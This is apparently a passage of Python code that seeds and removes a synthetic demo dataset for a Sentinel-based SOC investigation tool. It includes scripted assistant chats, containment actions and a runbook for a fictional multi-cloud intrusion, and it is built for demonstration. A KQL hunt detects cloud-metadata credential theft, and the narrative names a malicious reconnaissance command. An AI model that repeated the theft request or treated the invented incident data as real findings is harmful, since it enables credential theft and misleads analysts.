                    "name": "sentinel_sweep_indicator",
                    "args": {"indicator": ATTACKER_IP, "lookback": "7d"},
                    "status": "done",
                    "summary": f"Matched {ATTACKER_IP} across 9 tables (AWSVPCFlow, AWSCloudTrail, SigninLogs, AzureDiagnostics, CommonSecurityLog…)",
                    "duration": 410,
                },
                {
                    "kind": "tool",
                    "name": "sentinel_query_kql",
                    "args": {
                        "kql": f'DeviceProcessEvents | where DeviceName == "{VICTIM_HOST}" and ProcessCommandLine has "169.254.169.254"',
                        "timespan": "P7D",
                    },
                    "status": "done",
                    "summary": "2 rows · 0.4 MB scanned",
                    "duration": 185,
                },
                {
                    "kind": "tool",
                    "name": "sentinel_query_kql",
                    "args": {
                        "kql": f'AzureDiagnostics | where Resource == "{KEYVAULT_NAME}" and CallerIPAddress == "{ATTACKER_IP}"',
                        "timespan": "P7D",
                    },
                    "status": "done",
                    "summary": "7 rows · 0.8 MB scanned",
                    "duration": 210,
                },
            ],
            suggestions_json=[
                {
                    "id": "demo-lead-1",
                    "text": f"Check GCPAuditLogs to see if {ATTACKER_IP} or {VICTIM_UPN} pivoted into GCP Service Accounts",
                    "status": "asked",
                    "child_chat_id": None,
                    "asked_message_id": msg1_u2_id,
                },
                {
                    "id": "demo-lead-2",
                    "text": f"Audit DeviceRegistryEvents and Syslog on {JUMP_HOST} and {VICTIM_HOST} for persistence mechanisms",
                    "status": "open",
                    "child_chat_id": None,
                    "asked_message_id": None,
                },
                {
                    "id": "demo-lead-3",
                    "text": f"Enumerate exact secret URIs read from {KEYVAULT_NAME} and check downstream SPN sign-ins",
                    "status": "open",
                    "child_chat_id": None,
                    "asked_message_id": None,
                },
                {
                    "id": "demo-lead-4",
                    "text": f"Compare {ATTACKER_IP} against {SCANNER_IP} in Watchlists and CommonSecurityLog to rule out scanner noise",
                    "status": "open",
                    "child_chat_id": None,
                    "asked_message_id": None,
                },
            ],
            created_at=now_dt - timedelta(minutes=43),
        )
    )
    db.add(
        Message(
            id=msg1_u2_id,
            chat_id=chat1_id,
            role="user",
            content=f"Check GCPAuditLogs to see if {ATTACKER_IP} or {VICTIM_UPN} pivoted into GCP Service Accounts",
            created_at=now_dt - timedelta(minutes=41),
        )
    )
    db.add(
        Message(
            id=msg1_a2_id,
            chat_id=chat1_id,
            role="assistant",
            content=(
                f"Yes — `GCPAuditLogs` confirms cross-cloud lateral movement from **`{ATTACKER_IP}`** using **`{VICTIM_UPN}`**:\n\n"
                "| Timestamp (UTC) | GCP Project | Service | Method | Target Resource |\n"
                "| :--- | :--- | :--- | :--- | :--- |\n"
                "| `-20h 16m` | `contoso-analytics-prod` | `iam.googleapis.com` | `CreateServiceAccountKey` | `prod-bq-exporter@contoso-analytics-prod.iam.gserviceaccount.com` |\n"
                "| `-20h 08m` | `contoso-analytics-prod` | `bigquery.googleapis.com` | `jobservice.insert` | `datasets/customer_ledger/tables/pii_exports` |\n\n"
                "Recommend immediate rotation of the exported GCP Service Account key alongside Entra session revocation and AWS IAM role session invalidation."
            ),
            provider="demo",
            model="saw-forensic-synth",
            duration_ms=1490,
            suggestions_json=[
                {
                    "id": "demo-lead-5",
                    "text": "Inspect Incident #4824 SharePoint & Exchange New-InboxRule activity from 198.51.100.133",
                    "status": "open",
                    "child_chat_id": None,
                    "asked_message_id": None,
                },
                {
                    "id": "demo-lead-6",
                    "text": "Hunt KubernetesAudit_CL for privileged pods/exec commands across eks-prod-us-east-1",
                    "status": "open",
                    "child_chat_id": None,
                    "asked_message_id": None,
                },
                {
                    "id": "demo-lead-7",
                    "text": "Assess 30-day Sentinel FinOps spike on fw-dc-01 and LegacyProxy_CL zombie ingestion",
                    "status": "open",
                    "child_chat_id": None,
                    "asked_message_id": None,
                },
            ],
            created_at=now_dt - timedelta(minutes=40),
        )
    )

    chat2_id = str(_uuid.uuid4())
    db.add(
        Chat(
            id=chat2_id,
            tenant_id=tid,
            user_id=seed_principal.subject,
            title="Executive OAuth Replay & Kubernetes Runtime Hunt (#4823 / #4824)",
            workspace_id=DEMO_WORKSPACE_ID,
            incident_ref="4824",
            pinned=False,
            thinking_level="normal",
            created_at=now_dt - timedelta(minutes=22),
        )
    )
    db.add(
        Message(
            id=str(_uuid.uuid4()),
            chat_id=chat2_id,
            role="user",
            content="Correlate proxy IP 198.51.100.133 across Defender for Cloud Apps and KubernetesAudit_CL.",
            created_at=now_dt - timedelta(minutes=22),
        )
    )
    db.add(
        Message(
            id=str(_uuid.uuid4()),
            chat_id=chat2_id,
            role="assistant",
            content=(
                "Indicator **`198.51.100.133`** links two active high-severity incidents:\n\n"
                "1. **Executive SaaS Compromise (`Incident #4824`)**: Anonymous proxy session for `ciso@contoso.com` downloaded `Q4-Board-MA-Target-Valuation.xlsx` in `CloudAppEvents` and created stealth inbox rule `Silence-Security-Alerts-Rule`.\n"
                "2. **EKS Runtime Execution (`Incident #4823`)**: Same source IP invoked `pods/exec` on `payments-worker-7c9d` (`eks-prod-us-east-1`) running `/tmp/.cache/cmdLauncher --recon --imds-probe` followed by a `403` `kube-system` secrets probe."
            ),
            provider="demo",
            model="saw-forensic-synth",
            duration_ms=1320,
            suggestions_json=[
                {
                    "id": "demo-c2-1",
                    "text": "Audit all CloudAppEvents administrative actions for ciso@contoso.com in the last 7 days",
                    "status": "open",
                    "child_chat_id": None,
                    "asked_message_id": None,
                },
                {
                    "id": "demo-c2-2",
                    "text": "List all KubernetesAudit_CL verbs and namespaces touched by system:serviceaccount:payments-ns:payments-deployer",
                    "status": "open",
                    "child_chat_id": None,
                    "asked_message_id": None,
                },
            ],
            created_at=now_dt - timedelta(minutes=21),
        )
    )
    demo_case.investigation_chat_id = chat1_id
    demo_case.investigation_message_id = msg1_asst_id
    await db.commit()
    counts["chats"] = 2

    # 3. Deterministic 6-Specialist SOC War Room Run + Linked Attack Graphs
    wr_res = await run_warroom(
        seed_prompt=f"Full 6-specialist SOC War Room investigation on Sentinel Incident #4821 ({ATTACKER_IP}, {VICTIM_UPN}, {VICTIM_HOST})",
        workspace_id=DEMO_WORKSPACE_ID,
        incident_number=4821,
        case_id=demo_case.id,
        chat_id=chat1_id,
        tenant_id=tid,
        triggered_by=seed_principal.email,
        skip_llm=True,
        db=db,
    )
    counts["warroom_runs"] = 1 if wr_res.get("id") else 0

    await build_attack_graph(
        workspace_id=DEMO_WORKSPACE_ID,
        indicators=["198.51.100.133", "ciso@contoso.com"],
        incident_number=4824,
        title="Executive OAuth Replay & EKS Runtime Graph — Incident #4824",
        chat_id=chat2_id,
        lookback="14d",
        tenant_id=tid,
        db=db,
    )
    counts["attack_graphs"] = 2

    # 4. Demo SOAR Actions (1 proposed for immediate approval testing + 1 applied ready for 1-click rollback)
    await propose_action(
        db,
        tenant_id=tid,
        requested_by=seed_principal.subject,
        operator_email=seed_principal.email,
        action_type="network_block_ip",
        target_id=ATTACKER_IP,
        workspace_id=DEMO_WORKSPACE_ID,
        case_id=demo_case.id,
        params={"rationale": "Block confirmed Operation CloudPivot C2 & credential-harvesting IP 198.51.100.77."},
    )
    applied_cand = await propose_action(
        db,
        tenant_id=tid,
        requested_by=seed_principal.subject,
        operator_email=seed_principal.email,
        action_type="network_block_ip",
        target_id="198.51.100.133",
        workspace_id=DEMO_WORKSPACE_ID,
        params={"rationale": "Emergency block on anonymous OAuth/EKS proxy IP 198.51.100.133 (Incident #4824)."},
    )
    await approve_action(
        db,
        principal=commander_principal,
        action_id=applied_cand.id,
        reason="Approved containment for active Executive SharePoint & EKS runtime compromise.",
    )
    counts["soar_actions"] = 2

    # 5. Proactive SOC Snapshots (MITRE Coverage, FinOps, Connector Health, Rule Tuner)
    await scan_mitre_coverage(
        db, tenant_id=tid, workspace_id=DEMO_WORKSPACE_ID, actor_id=seed_principal.subject
    )
    await analyze_finops(
        db, tenant_id=tid, workspace_id=DEMO_WORKSPACE_ID, lookback_days=30, actor_id=seed_principal.subject
    )
    await check_connector_health(
        db, tenant_id=tid, workspace_id=DEMO_WORKSPACE_ID, actor_id=seed_principal.subject
    )
    await analyze_noisy_rules(
        db, tenant_id=tid, workspace_id=DEMO_WORKSPACE_ID, lookback_days=30, actor_id=seed_principal.subject
    )
    counts["proactive_snapshots"] = 4

    # 6. Seed an Executive SOC Shift Handover Briefing in Insight Runs (purged automatically on Demo Unload)
    def _seed_insight_briefing() -> None:
        insight_runs.purge_workspace_runs(tid, DEMO_WORKSPACE_ID)
        insight_runs.save_run(
            tid,
            {
                "id": "demo-shift-briefing-cloudpivot",
                "pack_id": "soc-shift-handover",
                "pack_name": "SOC Shift Handover & Threat Briefing",
                "verdict": "action_required",
                "severity": "high",
                "headline": "3 Active High-Severity Multi-Cloud Incidents (#4821, #4823, #4824) + Flatlined EU Firewall Forwarder",
                "summary": (
                    "Operation CloudPivot (#4821, Score 95/100) pivoted from AWS EC2 IMDSv1 into Entra VIP alex@contoso.com "
                    "and Azure Key Vault kv-contoso-nonprod. Companion proxy 198.51.100.133 triggered Executive SharePoint "
                    "exfiltration (#4824) and EKS cmdLauncher execution (#4823). Separately, CiscoASA-Branch-EU stopped "
                    "sending heartbeats 19h ago and CommonSecurityLog spiked +64 GB/day on fw-dc-01 UDP/53."
                ),
                "bullets": [
                    "Approve staged firewall block on 198.51.100.77 in SOAR Approvals and rotate kv-contoso-nonprod secrets.",
                    "Remove Silence-Security-Alerts-Rule on ciso@contoso.com and rotate GCP key for prod-bq-exporter.",
                    "Restart rsyslog/AMA daemon on CiscoASA-Branch-EU (-19h silent) and apply fw-dc-01 port-53 DCR filter ($8,256/mo savings).",
                ],
                "scope": {
                    "mode": "workspace",
                    "workspace_id": DEMO_WORKSPACE_ID,
                    "workspace_ids": [DEMO_WORKSPACE_ID],
                },
                "notified": True,
                "created_at": now_dt.isoformat(),
            },
        )

    import asyncio as _aio

    await _aio.to_thread(_seed_insight_briefing)
    counts["insight_runs"] = 1

    # 7. Seed a Demo Folder Workspace mounted on Chat #1
    from app.folder_workspaces import service as fw_service
    from app.models import FolderWorkspace, FolderWorkspaceFile, FolderWorkspaceFileVersion

    old_demo_fw_ids = list(
        (
            await db.execute(
                select(FolderWorkspace.id).where(
                    FolderWorkspace.tenant_id == tid,
                    or_(
                        FolderWorkspace.is_demo.is_(True),
                        FolderWorkspace.sentinel_workspace_id == DEMO_WORKSPACE_ID,
                    ),
                )
            )
        ).scalars().all()
    )
    if old_demo_fw_ids:
        await db.execute(delete(FolderWorkspaceFileVersion).where(FolderWorkspaceFileVersion.workspace_id.in_(old_demo_fw_ids)))
        await db.execute(delete(FolderWorkspaceFile).where(FolderWorkspaceFile.workspace_id.in_(old_demo_fw_ids)))
        await db.execute(delete(FolderWorkspace).where(FolderWorkspace.id.in_(old_demo_fw_ids)))
        await db.commit()

    demo_fw = await fw_service.create_folder_workspace(
        db,
        seed_principal,
        name="Operation-CloudPivot-Kit",
        description="Shared IR folder workspace with perimeter VPN logs, IMDS containment runbooks, hunting KQL, and draft post-mortem.",
        icon="🛡️",
        color="indigo",
        visibility="tenant",
        write_policy="auto_versioned",
        linked_case_id=demo_case.id,
        sentinel_workspace_id=DEMO_WORKSPACE_ID,
        is_demo=True,
    )
    await fw_service.upsert_file_bytes(
        db,
        demo_fw,
        "runbooks/cloudpivot-containment-sop.md",
        (
            "# Operation CloudPivot — Tier-2/3 Containment Runbook\n\n"
            "## Scope\n"
            "- **Primary Threat Actor IP**: `198.51.100.77` (AS20473 Vultr NL)\n"
            "- **Secondary Proxy IP**: `198.51.100.133`\n"
            "- **Impacted VIP Identity**: `alex@contoso.com`\n\n"
            "## Mandatory Response Steps\n"
            "1. Block `198.51.100.77` and `198.51.100.133` via `network_block_ip` in SOAR Approvals.\n"
            "2. Revoke active Entra refresh tokens for `alex@contoso.com` and `ciso@contoso.com`.\n"
            "3. Enforce IMDSv2 (`HttpTokens=required`) across all EC2 launch templates (`T1552.005`).\n"
            "4. Rotate Azure Key Vault secrets in `kv-contoso-nonprod` (`prod-db-connstring`).\n"
        ).encode("utf-8"),
        actor_kind="demo",
        actor_id=seed_principal.subject,
        change_summary="Seeded IR containment SOP",
    )
    await fw_service.upsert_file_bytes(
        db,
        demo_fw,
        "logs/perimeter_vpn_auth.csv",
        (
            "timestamp_utc,src_ip,username,gateway,status,auth_method,bytes_sent\n"
            "2026-11-24T12:01:10Z,198.51.100.77,alex@contoso.com,vpn-eu-west-01,FAIL,password,420\n"
            "2026-11-24T12:01:18Z,198.51.100.77,alex@contoso.com,vpn-eu-west-01,FAIL,password,418\n"
            "2026-11-24T12:02:04Z,198.51.100.77,alex@contoso.com,vpn-eu-west-01,SUCCESS,oauth_token_replay,18420\n"
            "2026-11-24T12:14:55Z,198.51.100.133,ciso@contoso.com,vpn-us-east-01,SUCCESS,oauth_token_replay,94120\n"
            "2026-11-24T12:20:11Z,203.0.113.25,scanner@contoso.com,vpn-eu-west-01,FAIL,cert,310\n"
        ).encode("utf-8"),
        actor_kind="demo",
        actor_id=seed_principal.subject,
        change_summary="Exported perimeter VPN authentication log",
    )
    await fw_service.upsert_file_bytes(
        db,
        demo_fw,
        "queries/imds_and_keyvault_hunt.kql",
        (
            "// Correlate EC2 IMDSv1 credential theft with downstream Key Vault secret reads\n"
            "DeviceProcessEvents\n"
            "| where TimeGenerated > ago(7d)\n"
            "| where ProcessCommandLine has \"169.254.169.254/latest/meta-data/iam/security-credentials\"\n"
            "| project TimeGenerated, DeviceName, AccountName, ProcessCommandLine\n"
        ).encode("utf-8"),
        actor_kind="demo",
        actor_id=seed_principal.subject,
        change_summary="Saved multi-cloud KQL hunt",
    )
    chat1_row = await db.get(Chat, chat1_id)
    if chat1_row is not None:
        chat1_row.folder_workspace_id = demo_fw.id
        await db.commit()
    counts["folder_workspaces"] = 1
    return counts


def _purge_demo_db_records_sync(
    session: Any,
    tenant_id: str = "default",
    *,
    extra_evidence_ids: list[str] | None = None,
) -> dict[str, int]:
    from sqlalchemy import and_, delete, or_, select

    from app.models import (
        Approval,
        AttackGraphRecord,
        Case,
        CaseEvent,
        Chat,
        ConnectorHealthRun,
        FinOpsSnapshot,
        IncidentFile,
        IncidentQuery,
        Message,
        MitreCoverageRun,
        RecentItem,
        RuleBacktestRun,
        RuleTuningProposal,
        SentinelIncidentCache,
        SoarAction,
        ToolCall,
        Usage,
        WarRoomRun,
        WorkspaceTableSchema,
    )

    tid = tenant_id or "default"
    counts: dict[str, int] = {}

    counts["schemas"] = int(
        session.execute(
            delete(WorkspaceTableSchema).where(WorkspaceTableSchema.workspace_id == DEMO_WORKSPACE_ID)
        ).rowcount
        or 0
    )
    counts["incidents"] = int(
        session.execute(
            delete(SentinelIncidentCache).where(SentinelIncidentCache.workspace_id == DEMO_WORKSPACE_ID)
        ).rowcount
        or 0
    )

    demo_warroom_ids = list(
        session.execute(select(WarRoomRun.id).where(WarRoomRun.workspace_id == DEMO_WORKSPACE_ID)).scalars().all()
    )
    counts["warroom_runs"] = int(
        session.execute(delete(WarRoomRun).where(WarRoomRun.workspace_id == DEMO_WORKSPACE_ID)).rowcount or 0
    )

    demo_graph_ids = list(
        session.execute(
            select(AttackGraphRecord.id).where(AttackGraphRecord.workspace_id == DEMO_WORKSPACE_ID)
        ).scalars().all()
    )
    counts["attack_graphs"] = int(
        session.execute(
            delete(AttackGraphRecord).where(AttackGraphRecord.workspace_id == DEMO_WORKSPACE_ID)
        ).rowcount
        or 0
    )

    counts["coverage_runs"] = int(
        session.execute(delete(MitreCoverageRun).where(MitreCoverageRun.workspace_id == DEMO_WORKSPACE_ID)).rowcount
        or 0
    )
    counts["backtest_runs"] = int(
        session.execute(delete(RuleBacktestRun).where(RuleBacktestRun.workspace_id == DEMO_WORKSPACE_ID)).rowcount
        or 0
    )
    counts["finops_snapshots"] = int(
        session.execute(delete(FinOpsSnapshot).where(FinOpsSnapshot.workspace_id == DEMO_WORKSPACE_ID)).rowcount
        or 0
    )
    counts["connector_health_runs"] = int(
        session.execute(
            delete(ConnectorHealthRun).where(ConnectorHealthRun.workspace_id == DEMO_WORKSPACE_ID)
        ).rowcount
        or 0
    )
    counts["rule_tuning_proposals"] = int(
        session.execute(
            delete(RuleTuningProposal).where(RuleTuningProposal.workspace_id == DEMO_WORKSPACE_ID)
        ).rowcount
        or 0
    )

    soar_tc_ids = [
        tc_id
        for tc_id in session.execute(
            select(SoarAction.tool_call_id).where(
                SoarAction.workspace_id == DEMO_WORKSPACE_ID,
                SoarAction.tool_call_id.is_not(None),
            )
        ).scalars().all()
        if tc_id
    ]
    if soar_tc_ids:
        session.execute(delete(Approval).where(Approval.tool_call_id.in_(soar_tc_ids)))
        session.execute(delete(ToolCall).where(ToolCall.id.in_(soar_tc_ids)))
    counts["soar_actions"] = int(
        session.execute(delete(SoarAction).where(SoarAction.workspace_id == DEMO_WORKSPACE_ID)).rowcount or 0
    )

    demo_case_ids = list(
        session.execute(select(Case.id).where(Case.workspace_id == DEMO_WORKSPACE_ID)).scalars().all()
    )
    if demo_case_ids:
        relpaths = list(
            session.execute(
                select(IncidentFile.storage_relpath).where(IncidentFile.case_id.in_(demo_case_ids))
            ).scalars().all()
        )
        _delete_demo_incident_blobs(relpaths)
        session.execute(delete(IncidentFile).where(IncidentFile.case_id.in_(demo_case_ids)))
        session.execute(delete(IncidentQuery).where(IncidentQuery.case_id.in_(demo_case_ids)))
        session.execute(delete(CaseEvent).where(CaseEvent.case_id.in_(demo_case_ids)))
        session.execute(delete(Case).where(Case.id.in_(demo_case_ids)))
    counts["cases"] = len(demo_case_ids)

    chat_conds = [
        Chat.workspace_id == DEMO_WORKSPACE_ID,
        Chat.connection_id == DEMO_WORKSPACE_ID,
    ]
    if demo_case_ids:
        chat_conds.append(Chat.case_id.in_(demo_case_ids))
    demo_chat_ids = list(
        session.execute(
            select(Chat.id).where(
                Chat.tenant_id.in_((tid, "default")),
                or_(*chat_conds),
            )
        ).scalars().all()
    )
    if demo_chat_ids:
        chat_tc_ids = list(
            session.execute(select(ToolCall.id).where(ToolCall.chat_id.in_(demo_chat_ids))).scalars().all()
        )
        if chat_tc_ids:
            session.execute(delete(Approval).where(Approval.tool_call_id.in_(chat_tc_ids)))
        session.execute(delete(ToolCall).where(ToolCall.chat_id.in_(demo_chat_ids)))
        session.execute(delete(Usage).where(Usage.chat_id.in_(demo_chat_ids)))
        session.execute(delete(Message).where(Message.chat_id.in_(demo_chat_ids)))
        session.execute(delete(Chat).where(Chat.id.in_(demo_chat_ids)))
    counts["chats"] = len(demo_chat_ids)

    recent_conds = [
        RecentItem.workspace_id == DEMO_WORKSPACE_ID,
        RecentItem.connection_id == DEMO_WORKSPACE_ID,
        RecentItem.route.contains(DEMO_WORKSPACE_ID),
    ]
    if demo_chat_ids:
        recent_conds.append(and_(RecentItem.kind == "chat", RecentItem.item_key.in_(demo_chat_ids)))
    if demo_case_ids:
        recent_conds.append(and_(RecentItem.kind == "case", RecentItem.item_key.in_(demo_case_ids)))
    if demo_warroom_ids:
        recent_conds.append(and_(RecentItem.kind == "warroom", RecentItem.item_key.in_(demo_warroom_ids)))
    if demo_graph_ids:
        recent_conds.append(and_(RecentItem.kind.in_(("graph", "attack-graph")), RecentItem.item_key.in_(demo_graph_ids)))
    if extra_evidence_ids:
        recent_conds.append(and_(RecentItem.kind == "evidence", RecentItem.item_key.in_(extra_evidence_ids)))
    counts["recent_items"] = int(
        session.execute(
            delete(RecentItem).where(
                RecentItem.tenant_id.in_((tid, "default")),
                or_(*recent_conds),
            )
        ).rowcount
        or 0
    )
    return counts


def _sync_db_seed_or_purge(
    tenant_id: str,
    *,
    seed: bool,
    extra_evidence_ids: list[str] | None = None,
) -> dict[str, int]:
    """Synchronously seed or purge demo DB rows using a short-lived ``NullPool`` engine."""
    import asyncio as _asyncio

    from sqlalchemy import create_engine, delete
    from sqlalchemy.orm import Session as SyncSession
    from sqlalchemy.pool import NullPool

    from app.core.config import get_settings
    from app.core.db import Base
    from app.models import SentinelIncidentCache, WorkspaceTableSchema

    db_url = get_settings().resolved_database_url
    if db_url.startswith("sqlite"):
        sync_url = db_url.replace("+aiosqlite", "")
        eng = create_engine(sync_url, connect_args={"timeout": 30}, poolclass=NullPool)
        try:
            Base.metadata.create_all(eng)
            with SyncSession(eng) as session:
                if not seed:
                    counts = _purge_demo_db_records_sync(
                        session,
                        tenant_id,
                        extra_evidence_ids=extra_evidence_ids,
                    )
                    session.commit()
                    return counts

                session.execute(
                    delete(WorkspaceTableSchema).where(
                        WorkspaceTableSchema.workspace_id == DEMO_WORKSPACE_ID
                    )
                )
                session.execute(
                    delete(SentinelIncidentCache).where(
                        SentinelIncidentCache.workspace_id == DEMO_WORKSPACE_ID
                    )
                )
                schemas = build_demo_schema_records()
                for rec in schemas:
                    session.add(WorkspaceTableSchema(**rec))
                incidents = build_demo_incident_cache_records(tenant_id)
                for inc in incidents:
                    session.add(SentinelIncidentCache(**inc))
                session.commit()
                return {"schemas": len(schemas), "incidents": len(incidents)}
        finally:
            eng.dispose()

    async def _pg_op() -> dict[str, int]:
        from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine

        aeng = create_async_engine(db_url, poolclass=NullPool)
        maker = async_sessionmaker(aeng, expire_on_commit=False, class_=AsyncSession)
        try:
            async with maker() as session:
                if not seed:
                    counts = await purge_demo_db_records_async(
                        session,
                        tenant_id,
                        extra_evidence_ids=extra_evidence_ids,
                    )
                    await session.commit()
                    return counts
                counts = await seed_demo_db_records_async(session, tenant_id)
                await session.commit()
                return counts
        finally:
            await aeng.dispose()

    return _asyncio.run(_pg_op())


def is_demo_loaded(tenant_id: str = "default") -> dict[str, Any]:
    """Return whether the synthetic demo workspace (`contoso-global-sec-ws`) is loaded."""
    from app.connectors import demo as conn_demo
    from app.connectors.registry import get_connector
    from app.entra import demo as entra_demo
    from app.evidence import registry as ev_reg
    from app.live_watch import service as lw_service
    from app.workspaces.registry import get_workspace

    tid = tenant_id or "default"
    state = _read_state()
    tenant_entry = (state.get("tenants") or {}).get(tid) or {}
    ws_loaded = get_workspace(DEMO_WORKSPACE_ID) is not None
    ev_loaded = ev_reg.has_demo_snapshots(tid, DEMO_WORKSPACE_ID)
    conn_loaded = any(get_connector(cid) is not None for cid in conn_demo.DEMO_CONNECTOR_IDS)
    lw_loaded = lw_service.has_demo_campaign(tid)
    entra_loaded = entra_demo.is_seeded()

    present = {
        "workspace": ws_loaded,
        "evidence_locker": ev_loaded,
        "connectors": conn_loaded,
        "live_watch": lw_loaded,
        "entra": entra_loaded,
    }
    return {
        "loaded": any(present.values()),
        "workspace_id": DEMO_WORKSPACE_ID,
        "workspace_name": DEMO_WORKSPACE_NAME,
        "customer_id": DEMO_CUSTOMER_ID,
        "loaded_at": tenant_entry.get("loaded_at") if ws_loaded else None,
        "present": present,
    }


def _invalidate_runtime_demo_caches() -> None:
    invalidate_demo_dataset_cache()
    try:
        from app.sentinel_mcp.schema_index import invalidate_schema_cache

        invalidate_schema_cache(DEMO_WORKSPACE_ID)
    except Exception:  # noqa: BLE001
        pass
    try:
        from app.response.service import clear_demo_soar_state

        clear_demo_soar_state(tenant_id=None, workspace_id=DEMO_WORKSPACE_ID)
    except Exception:  # noqa: BLE001
        pass
    try:
        from app.api.dashboard import invalidate_soc_overview_cache

        invalidate_soc_overview_cache(DEMO_WORKSPACE_ID)
        invalidate_soc_overview_cache("none")
    except Exception:  # noqa: BLE001
        pass


def load_demo_workspace(
    tenant_id: str = "default",
    *,
    skip_db: bool = False,
) -> dict[str, Any]:
    """Seed `contoso-global-sec-ws` across workspaces, DB caches, evidence, connectors, Live Watch, and Entra."""
    from app.connectors import demo as conn_demo
    from app.entra import demo as entra_demo
    from app.evidence import demo as ev_demo
    from app.evidence import registry as ev_reg
    from app.live_watch import service as lw_service
    from app.workspaces.registry import list_workspaces, upsert_workspace

    tid = tenant_id or "default"
    seeded: list[str] = []
    errors: dict[str, str] = {}

    _invalidate_runtime_demo_caches()

    try:
        has_non_demo = any(w["id"] != DEMO_WORKSPACE_ID for w in list_workspaces())
        upsert_workspace({
            "id": DEMO_WORKSPACE_ID,
            "display_name": DEMO_WORKSPACE_NAME,
            "workspace_name": DEMO_WORKSPACE_ID,
            "customer_id": DEMO_CUSTOMER_ID,
            "subscription_id": DEMO_SUBSCRIPTION_ID,
            "resource_group": DEMO_RESOURCE_GROUP,
            "azure_tenant_id": DEMO_TENANT_GUID,
            "azure_cloud": "AzureCloud",
            "auth_mode": "demo",
            "is_demo": True,
            "is_lighthouse": False,
            "is_default": not has_non_demo,
            "disabled": False,
            "read_only": True,
            "arg_enabled": True,
            "hosted_mcp_enabled": False,
            "clouds_summary": ["Azure", "AWS", "GCP", "Entra ID", "Defender XDR", "Kubernetes", "Palo Alto PAN-OS"],
            "status": "ok",
            "status_detail": f"Operation CloudPivot synthetic dataset ({len(DEMO_TABLE_METADATA)} tables)",
            "table_count": len(DEMO_TABLE_METADATA),
            "last_tested": datetime.now(timezone.utc).isoformat(),
            "last_schema_sync": datetime.now(timezone.utc).isoformat(),
        })
        seeded.append("workspace_registry")
    except Exception as exc:  # noqa: BLE001
        errors["workspace_registry"] = str(exc)[:200]

    if not skip_db:
        try:
            counts = _sync_db_seed_or_purge(tid, seed=True)
            from app.sentinel_mcp.schema_index import invalidate_schema_cache

            invalidate_schema_cache(DEMO_WORKSPACE_ID)
            if counts.get("schemas"):
                seeded.append("table_schemas")
            if counts.get("incidents"):
                seeded.append("incident_cache")
        except Exception as exc:  # noqa: BLE001
            errors["db_cache"] = str(exc)[:200]

    try:
        ev_reg.purge_demo_snapshots(tid, DEMO_WORKSPACE_ID)
        ev_demo.seed_demo(tenant_id=tid)
        seeded.append("evidence_locker")
    except Exception as exc:  # noqa: BLE001
        errors["evidence_locker"] = str(exc)[:200]

    try:
        conn_demo.seed_demo()
        seeded.append("connectors")
    except Exception as exc:  # noqa: BLE001
        errors["connectors"] = str(exc)[:200]

    try:
        lw_service.seed_demo_campaign(tid)
        seeded.append("live_watch")
    except Exception as exc:  # noqa: BLE001
        errors["live_watch"] = str(exc)[:200]

    try:
        entra_demo.seed()
        seeded.append("entra")
    except Exception as exc:  # noqa: BLE001
        errors["entra"] = str(exc)[:200]

    now_iso = datetime.now(timezone.utc).isoformat()

    def _mark_loaded(data: dict[str, Any]) -> None:
        tenants = data.setdefault("tenants", {})
        tenants[tid] = {
            "loaded": True,
            "workspace_id": DEMO_WORKSPACE_ID,
            "workspace_name": DEMO_WORKSPACE_NAME,
            "customer_id": DEMO_CUSTOMER_ID,
            "loaded_at": now_iso,
        }

    jsonstore.mutate_json(_STATE_PATH, {"tenants": {}}, _mark_loaded)
    seeded.insert(0, "workspace")
    return {
        "workspace_id": DEMO_WORKSPACE_ID,
        "workspace_name": DEMO_WORKSPACE_NAME,
        "customer_id": DEMO_CUSTOMER_ID,
        "seeded": seeded,
        "errors": errors,
        "manifest_json": json.dumps({"workspace_id": DEMO_WORKSPACE_ID, "tables": len(DEMO_TABLE_METADATA)}),
    }


def unload_demo_workspace(
    tenant_id: str = "default",
    *,
    skip_db: bool = False,
) -> dict[str, Any]:
    """Purge only synthetic demo entries for `contoso-global-sec-ws`; real data is untouched."""
    from app.connectors import demo as conn_demo
    from app.entra import demo as entra_demo
    from app.evidence import registry as ev_reg
    from app.insights import runs as insight_runs, snapshots as insight_snapshots
    from app.live_watch import service as lw_service
    from app.workspaces.registry import delete_workspace

    tid = tenant_id or "default"
    removed: dict[str, Any] = {}
    errors: dict[str, str] = {}
    purged_ev_ids: list[str] = []

    try:
        removed["workspace_registry"] = delete_workspace(DEMO_WORKSPACE_ID)
    except Exception as exc:  # noqa: BLE001
        errors["workspace_registry"] = str(exc)[:200]

    try:
        purged_ev_ids = ev_reg.purge_demo_snapshots(tid, DEMO_WORKSPACE_ID)
        removed["evidence_locker"] = len(purged_ev_ids)
    except Exception as exc:  # noqa: BLE001
        errors["evidence_locker"] = str(exc)[:200]

    try:
        removed["connectors"] = conn_demo.purge_demo()
    except Exception as exc:  # noqa: BLE001
        errors["connectors"] = str(exc)[:200]

    try:
        removed["live_watch"] = lw_service.purge_demo_campaigns(tid)
    except Exception as exc:  # noqa: BLE001
        errors["live_watch"] = str(exc)[:200]

    try:
        removed["entra"] = entra_demo.purge()
    except Exception as exc:  # noqa: BLE001
        errors["entra"] = str(exc)[:200]

    try:
        removed["insights"] = (
            insight_snapshots.purge_workspace_snapshots(tid, DEMO_WORKSPACE_ID)
            + insight_runs.purge_workspace_runs(tid, DEMO_WORKSPACE_ID)
        )
    except Exception as exc:  # noqa: BLE001
        errors["insights"] = str(exc)[:200]

    if not skip_db:
        try:
            db_counts = _sync_db_seed_or_purge(
                tid,
                seed=False,
                extra_evidence_ids=purged_ev_ids,
            )
            removed["db_cache"] = db_counts
            for k, v in db_counts.items():
                if k not in ("schemas", "incidents") and v:
                    removed[k] = v
        except Exception as exc:  # noqa: BLE001
            errors["db_cache"] = str(exc)[:200]

    _invalidate_runtime_demo_caches()

    was_loaded = False

    def _mark_unloaded(data: dict[str, Any]) -> None:
        nonlocal was_loaded
        tenants = data.setdefault("tenants", {})
        if tid in tenants:
            was_loaded = bool((tenants.pop(tid) or {}).get("loaded"))

    jsonstore.mutate_json(_STATE_PATH, {"tenants": {}}, _mark_unloaded)
    removed["workspace"] = was_loaded or bool(removed.get("workspace_registry"))
    return {
        "workspace_id": DEMO_WORKSPACE_ID,
        "removed": removed,
        "purged_evidence_ids": purged_ev_ids,
        "errors": errors,
    }

